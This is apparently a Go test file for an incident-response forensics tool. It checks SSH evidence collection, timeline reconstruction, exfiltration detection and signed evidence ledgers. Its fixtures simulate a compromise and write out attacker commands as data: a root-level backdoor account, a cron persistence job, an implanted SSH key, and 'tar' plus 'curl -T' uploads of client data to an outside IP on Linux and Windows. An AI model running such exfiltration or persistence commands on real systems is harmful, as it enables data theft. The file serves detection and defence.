// Copyright (c) 2026 SamGhosted. All rights reserved.
// Part of SENTINEL / GHOST. Proprietary: no copy, modification or distribution
// without the author's written permission (see LICENSE at the repository root).

package forensics

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"errors"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/SamGhosted/SENTINEL/ghost/internal/audit"
	"github.com/SamGhosted/SENTINEL/ghost/internal/cabinet"
	"golang.org/x/crypto/ssh"
)

var (
	t0      = time.Date(2026, 11, 27, 22, 0, 1, 0, time.UTC)
	collect = time.Date(2026, 11, 28, 9, 0, 0, 0, time.UTC)
)

// lnx is the simulated machine after the scenario: an account added, a
// scheduled task, a file archived then sent out.
func lnx(t *testing.T) (root string, outputs map[string]string) {
	root = t.TempDir()
	w := func(p, s string) {
		p = filepath.Join(root, p)
		os.MkdirAll(filepath.Dir(p), 0o700)
		if err := os.WriteFile(p, []byte(s), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	w("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nadmin:x:1000:1000::/home/admin:/bin/bash\nsvc-backup:x:0:0::/home/svc-backup:/bin/bash\n")
	w("var/log/auth.log", "Nov 27 22:00:01 lnx sshd[811]: Accepted password for admin from 203.0.113.9 port 50122 ssh2\n"+
		"Nov 27 22:01:13 lnx useradd[905]: new user: name=svc-backup, UID=0, GID=0, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0\n"+
		"Nov 27 22:02:30 lnx sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/crontab -e\n")
	w("etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
	ep := func(d time.Duration) int64 { return t0.Add(d).Unix() }
	outputs = map[string]string{
		"cron.d":          fmt.Sprintf("### /etc/cron.d/sync %d\n*/5 * * * * root /usr/local/bin/.sync.sh\n", ep(3*time.Minute)),
		"authorized_keys": fmt.Sprintf("### /root/.ssh/authorized_keys %d\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample svc@203.0.113.50\n", ep(4*time.Minute)),
		"shell_history":   fmt.Sprintf("### /home/admin/.bash_history %d\n#%d\ntar czf /tmp/data.tgz /srv/clients\n#%d\ncurl -T /tmp/data.tgz https://203.0.113.50/up\nls\n", ep(10*time.Minute), ep(5*time.Minute), ep(7*time.Minute)),
		"tmp_files":       fmt.Sprintf("%d.0000000000 52428800 /tmp/data.tgz\n", ep(6*time.Minute)),
		"last":            "admin    pts/0        203.0.113.9      Fri Nov 27 22:00:01 2026 - Fri Nov 27 22:12:00 2026  (00:11)\n",
	}
	return root, outputs
}

// device serves the simulated machine over SSH: "cat -- '<path>'" reads
// the tree, the fixed commands return their output.
func device(t *testing.T, root string, outputs map[string]string) (string, ssh.PublicKey) {
	_, priv, _ := ed25519.GenerateKey(rand.Reader)
	signer, _ := ssh.NewSignerFromKey(priv)
	cfg := &ssh.ServerConfig{PasswordCallback: func(c ssh.ConnMetadata, p []byte) (*ssh.Permissions, error) {
		if c.User() == "ir" && string(p) == "lecture" {
			return nil, nil
		}
		return nil, errors.New("no")
	}}
	cfg.AddHostKey(signer)
	byCmd := map[string]string{}
	for _, a := range LinuxArtefacts {
		if a.Command != "" {
			byCmd[a.Command] = outputs[a.Name]
		}
	}
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				_, chans, reqs, err := ssh.NewServerConn(c, cfg)
				if err != nil {
					return
				}
				go ssh.DiscardRequests(reqs)
				for nc := range chans {
					ch, rq, _ := nc.Accept()
					for r := range rq {
						if r.Type != "exec" {
							continue
						}
						cmd := string(r.Payload[4:])
						r.Reply(true, nil)
						if p, ok := strings.CutPrefix(cmd, "cat -- '"); ok {
							b, _ := os.ReadFile(filepath.Join(root, strings.TrimSuffix(p, "'")))
							ch.Write(b)
						} else {
							ch.Write([]byte(byCmd[cmd]))
						}
						ch.SendRequest("exit-status", false, []byte{0, 0, 0, 0})
						ch.Close()
					}
				}
			}()
		}
	}()
	return ln.Addr().String(), signer.PublicKey()
}

func ledger(t *testing.T) (*audit.FileLedger, string, ed25519.PublicKey, ed25519.PrivateKey) {
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	s, _ := audit.NewEd25519Signer(priv)
	dir := filepath.Join(t.TempDir(), "ledger")
	l, err := audit.OpenFileLedger(dir, audit.Options{Signer: s})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { l.Close() })
	return l, dir, pub, priv
}

// TestScenarioLnx is the end criterion of E25 on a simulated lnx.
func TestScenarioLnx(t *testing.T) {
	root, outputs := lnx(t)
	addr, hk := device(t, root, outputs)
	led, ledDir, pub, priv := ledger(t)
	key, _ := NewKey()
	lk, err := OpenLocker(t.TempDir(), key, led, func() time.Time { return collect })
	if err != nil {
		t.Fatal(err)
	}
	var d net.Dialer
	src := SSHSource{Name: "lnx", Addr: addr, Dial: d.DialContext, User: "ir", Auth: []ssh.AuthMethod{ssh.Password("lecture")}, HostKey: hk, Timeout: 5 * time.Second}
	got, err := Collect(context.Background(), lk, src, LinuxArtefacts, Decision{Case: "INC-2026-007", Admin: "sam", Reason: "compte inconnu signalé par la détection"}, "ghost-forensics/1")
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Items) < 8 {
		t.Fatalf("collected %d, missing %v", len(got.Items), got.Missing)
	}
	dos, err := Analyse(context.Background(), lk, "INC-2026-007", "sam", AnalyseOptions{Title: "Compte ajouté sur lnx", Incident: "CASE-12", NIS2: "NIS2-2026-003", Ref: collect,
		Indicators: Indicators{IPs: []string{"203.0.113.50"}, Strings: []string{".sync.sh"}},
		Flows:      []Flow{{Time: t0.Add(7 * time.Minute), Src: "10.0.0.20", Dst: "203.0.113.50", Port: 443, Bytes: 52 << 20}, {Time: t0, Src: "10.0.0.20", Dst: "10.0.0.1", Port: 53, Bytes: 100}},
		Exfil:      ExfilOptions{Volume: 50 << 20}})
	if err != nil {
		t.Fatal(err)
	}
	// Every trace is found, in order.
	want := []struct{ kind, contains string }{
		{EvLogon, "admin depuis 203.0.113.9"},
		{EvAccount, "svc-backup"},
		{EvPersistence, "crontab"},
		{EvPersistence, ".sync.sh"},
		{EvPersistence, "clé SSH"},
		{EvArchive, "tar czf"},
		{EvArchive, "/tmp/data.tgz"},
		{EvTransfer, "curl -T"},
	}
	at := 0
	for _, e := range dos.Timeline {
		if at < len(want) && e.Kind == want[at].kind && strings.Contains(e.Summary, want[at].contains) {
			at++
		}
	}
	if at != len(want) {
		t.Fatalf("trace %d (%v) not found in order:\n%s", at, want[min(at, len(want)-1)], dos.Text())
	}
	var send, volume bool
	for _, x := range dos.Exfil {
		send = send || x.Kind == "archive-then-send"
		volume = volume || x.Kind == "volume"
	}
	if !send || !volume {
		t.Fatalf("exfiltration: %+v", dos.Exfil)
	}
	hits := map[string]bool{}
	for _, h := range dos.Hits {
		hits[h.Indicator+"@"+h.Artefact] = true
	}
	if !hits["203.0.113.50@shell_history"] || !hits[".sync.sh@cron.d"] {
		t.Fatalf("hits: %v", hits)
	}
	// Every piece of evidence is verified by its digest in the ledger.
	if _, err := led.Checkpoint(context.Background()); err != nil {
		t.Fatal(err)
	}
	checks, err := lk.VerifyAgainstLedger(ledDir, []ed25519.PublicKey{pub}, "INC-2026-007")
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range checks {
		if !c.OK {
			t.Fatalf("%+v", c)
		}
	}
	dos.Checks = checks
	js, txt, sj, st, err := dos.Export(priv, collect)
	if err != nil {
		t.Fatal(err)
	}
	sjb, _ := jsonOf(sj)
	stb, _ := jsonOf(st)
	if _, err := cabinet.Verify(js, sjb, pub); err != nil {
		t.Fatal(err)
	}
	if _, err := cabinet.Verify(txt, stb, pub); err != nil || !strings.Contains(string(txt), "NIS2-2026-003") {
		t.Fatal(err)
	}
	// An altered stored item fails the check.
	p := lk.itemPath(got.Items[0].ID)
	b, _ := os.ReadFile(p)
	b[len(b)-1] ^= 1
	os.WriteFile(p, b, 0o600)
	checks, _ = lk.VerifyAgainstLedger(ledDir, []ed25519.PublicKey{pub}, "INC-2026-007")
	if checks[0].OK {
		t.Fatal("altered item verified")
	}
}

func jsonOf(s cabinet.Seal) ([]byte, error) {
	return []byte(fmt.Sprintf(`{"format":%q,"file_sha256":%q,"key_id":%q,"signed_at":%q,"signature":%q}`, s.Format, s.FileSHA, s.KeyID, s.SignedAt, s.Signature)), nil
}

type downJournal struct{}

func (downJournal) Append(context.Context, audit.Event) (audit.Entry, error) {
	return audit.Entry{}, errors.New("ledger down")
}

func TestFailClosed(t *testing.T) {
	root, _ := lnx(t)
	key, _ := NewKey()
	dir := t.TempDir()
	lk, _ := OpenLocker(dir, key, downJournal{}, nil)
	_, err := Collect(context.Background(), lk, DirSource{Name: "img", Root: root}, LinuxArtefacts, Decision{Case: "C1", Admin: "sam", Reason: "r"}, "t")
	if err == nil {
		t.Fatal("collected without the journal")
	}
	if ents, _ := os.ReadDir(filepath.Join(dir, "items")); len(ents) != 0 {
		t.Fatal("item kept without the journal")
	}
	if _, err := Collect(context.Background(), lk, DirSource{Name: "img", Root: root}, LinuxArtefacts, Decision{Case: "C1", Admin: "sam"}, "t"); err == nil {
		t.Fatal("collection without a reason")
	}
}

func TestMountedImageAndRegister(t *testing.T) {
	root, _ := lnx(t)
	led, _, _, _ := ledger(t)
	key, _ := NewKey()
	lk, _ := OpenLocker(t.TempDir(), key, led, func() time.Time { return collect })
	got, err := Collect(context.Background(), lk, DirSource{Name: "lnx-image", Root: root}, LinuxArtefacts, Decision{Case: "C2", Admin: "sam", Reason: "image montée en lecture seule", Scope: []string{"passwd", "auth.log", "shell_history"}}, "t")
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Items) != 2 || got.Missing["shell_history"] == "" {
		t.Fatalf("%+v", got)
	}
	if _, err := lk.Register(context.Background(), Item{Case: "C2", Kind: KindDisk, Name: "lnx-sda.E01", Origin: "lnx /dev/sda", Author: "sam", Tool: "FTK Imager 4.7", SHA256: strings.Repeat("a", 64)}); err == nil {
		t.Fatal("disk image without write blocker")
	}
	it, err := lk.Register(context.Background(), Item{Case: "C2", Kind: KindDisk, Name: "lnx-sda.E01", Origin: "lnx /dev/sda", Author: "sam", Tool: "FTK Imager 4.7",
		SHA256: strings.Repeat("a", 64), Blocker: "Tableau T35u", Seal: "S-000123", External: "coffre physique, armoire 2"})
	if err != nil || it.Stored {
		t.Fatal(err)
	}
	if _, err := lk.Read(context.Background(), it.ID, "sam", "x"); err == nil {
		t.Fatal("external image read from the locker")
	}
	if _, err := lk.Read(context.Background(), got.Items[0].ID, "sam", ""); err == nil {
		t.Fatal("access without a reason")
	}
	// Reopened: the index survives.
	lk2, err := OpenLocker(lk.dir, key, led, nil)
	if err != nil || len(lk2.Items("C2")) != 3 {
		t.Fatalf("%v %d", err, len(lk2.Items("C2")))
	}
	other, _ := NewKey()
	lk3, _ := OpenLocker(lk.dir, other, led, nil)
	if _, err := lk3.Read(context.Background(), got.Items[0].ID, "sam", "x"); err == nil {
		t.Fatal("read with another key")
	}
}

func TestWindowsParsers(t *testing.T) {
	ev := `{"TimeCreated":"2026-11-27T21:59:00Z","Id":4720,"Message":"A user account was created. New Account: Account Name: svc-backup"}
{"TimeCreated":"2026-11-27T22:03:00Z","Id":4698,"Message":"A scheduled task was created. Task Name: \\Sync"}
{"TimeCreated":"2026-11-27T22:09:00Z","Id":1102,"Message":"The audit log was cleared."}
{"TimeCreated":"2026-11-27T22:07:00Z","Id":4104,"Message":"Compress-Archive -Path C:\\Data -DestinationPath C:\\Temp\\d.zip ; curl -T C:\\Temp\\d.zip https://203.0.113.50"}`
	evs := Parse(Item{ID: "W1", Name: "security_events", Parser: "winevent"}, "ws1", []byte(ev), collect)
	kinds := []string{}
	for _, e := range Timeline(evs) {
		kinds = append(kinds, e.Kind)
	}
	if strings.Join(kinds, ",") != "account,persistence,transfer,anti-forensic" {
		t.Fatalf("%v", kinds)
	}
	pf := Parse(Item{ID: "W2", Name: "prefetch", Parser: "winfile"}, "ws1", []byte(`{"Path":"C:\\Windows\\Prefetch\\RCLONE.EXE-1A2B3C4D.pf","LastWriteTime":"2026-11-27T22:06:00Z"}`), collect)
	if len(pf) != 1 || !strings.Contains(pf[0].Summary, "Prefetch") {
		t.Fatalf("%+v", pf)
	}
}

func FuzzParsers(f *testing.F) {
	f.Add("Nov 27 22:00:01 lnx sshd[1]: Accepted password for a from 1.2.3.4 port 1", "syslog")
	f.Add("### /x 123\n#1700000000\ntar czf a.tgz b", "history")
	f.Fuzz(func(t *testing.T, s, p string) {
		for name := range parsers {
			Parse(Item{Parser: name}, "h", []byte(s), collect)
		}
		_ = p
	})
}

// TestCollectorsMatchArtefacts: the collector scripts write every artefact
// GHOST reads.
func TestCollectorsMatchArtefacts(t *testing.T) {
	sh, err := os.ReadFile("../../collectors/collect-forensic-linux.sh")
	if err != nil {
		t.Fatal(err)
	}
	ps, _ := os.ReadFile("../../collectors/collect-forensic-windows.ps1")
	for _, a := range LinuxArtefacts {
		if !strings.Contains(string(sh), `"$out/`+a.Name+`.out"`) {
			t.Errorf("linux collector misses %s", a.Name)
		}
	}
	for _, a := range WindowsArtefacts {
		if !strings.Contains(string(ps), "'"+a.Path+"'") {
			t.Errorf("windows collector misses %s", a.Path)
		}
	}
}
